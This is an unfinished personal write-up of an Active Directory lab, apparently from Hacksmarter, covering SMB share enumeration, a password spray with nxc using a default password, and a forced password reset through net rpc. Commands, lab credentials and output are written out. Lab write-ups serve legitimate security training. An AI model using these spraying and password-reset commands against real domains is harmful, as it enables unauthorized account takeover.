# Attacktive Directory
- Platform:  Hacksmarter
- Link: https://www.hacksmarter.org/courses/3d1021e5-39bf-41a6-8120-0d9b3e9c5431/take/welcome-easy-
- OS: 
- Tags: 

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=WELCOME.local
IP=10.0.30.53
USER=a.harris
PASS='Welcome2025!@'

## Enumeration 

### smbclient 

```
mbclient //$IP/'Human Resources' -U 'e.hills'                   
Password for [WORKGROUP\e.hills]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Sep 14 07:20:17 2025
  ..                                  D        0  Sun Sep 14 04:11:19 2025
  Welcome 2025 Holiday Schedule.pdf      A    84715  Sun Sep 14 06:18:12 2025
  Welcome Benefits.pdf                A    81466  Sun Sep 14 06:18:12 2025
  Welcome Handbook Excerpts.pdf       A    82644  Sun Sep 14 06:18:12 2025
  Welcome Performance Review Guide.pdf      A    79823  Sun Sep 14 06:18:12 2025
  Welcome Start Guide.pdf             A    89511  Sun Sep 14 06:18:12 2025

                15568127 blocks of size 4096. 11923423 blocks available
smb: \> 

```

#### Geting a default credentail **Welcome2025!@** for password spraying

#### Geting users list

```

nxc smb $IP -u "$USER" -p "$PASS" --users 
SMB         10.0.30.53      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.30.53      445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025! 
SMB         10.0.30.53      445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.30.53      445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.0.30.53      445    DC01             Administrator                 2025-09-13 16:24:04 0       Built-in account for administering the computer/domain 
SMB         10.0.30.53      445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.0.30.53      445    DC01             krbtgt                        2025-09-13 16:40:39 0       Key Distribution Center Service Account 
SMB         10.0.30.53      445    DC01             e.hills                       2025-09-13 20:41:15 0        
SMB         10.0.30.53      445    DC01             j.crickets                    2025-09-13 20:43:53 0        
SMB         10.0.30.53      445    DC01             e.blanch                      2025-09-13 20:49:13 0        
SMB         10.0.30.53      445    DC01             i.park                        2025-09-14 04:23:03 0       IT Intern 
SMB         10.0.30.53      445    DC01             j.johnson                     2025-09-13 20:58:15 0        
SMB         10.0.30.53      445    DC01             a.harris                      2025-09-13 20:59:13 0        
SMB         10.0.30.53      445    DC01             svc_ca                        2025-09-14 00:19:35 0        
SMB         10.0.30.53      445    DC01             svc_web                       2025-09-13 21:40:40 0       Web Server in Progress 
SMB         10.0.30.53      445    DC01             [*] Enumerated 11 local users: WELCOME
```

#### spray
```
nxc smb $IP -u users.txt -p 'Welcome2025!@' --continue-on-success 
SMB         10.0.30.53      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                             
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\e.hills:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\j.crickets:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\e.blanch:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\i.park:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\j.johnson:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@ 
SMB         10.0.30.53      445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\svc_ca:Welcome2025!@ STATUS_LOGON_FAILURE 
SMB         10.0.30.53      445    DC01             [-] WELCOME.local\svc_web:Welcome2025!@ STATUS_LOGON_FAILURE 


```

DOMAIN=WELCOME.local
IP=10.0.30.53
USER=a.harris
PASS='Welcome2025!@'
TUSER=i.park
### Pivot 

![](assets/Pasted%20image%2020261228204402.png)

#### Force Change Password

```
net rpc password "$TUSER" "newP@ssword2022" -U "$DOMAIN"/"$USER"%"$PASS" -S "$DOMAIN"
```

#### same attack mechod
![](assets/Pasted%20image%2020261228205623.png)

DOMAIN=WELCOME.local
IP=10.0.30.53
USER=i.park
PASS='newP@ssword2022'
	TUSER=svc_ca
TUSER=svc_web

## Initial Access 
## Privilege Escalation 
## Post Exploitation 
## Flags 
## Summary 
## References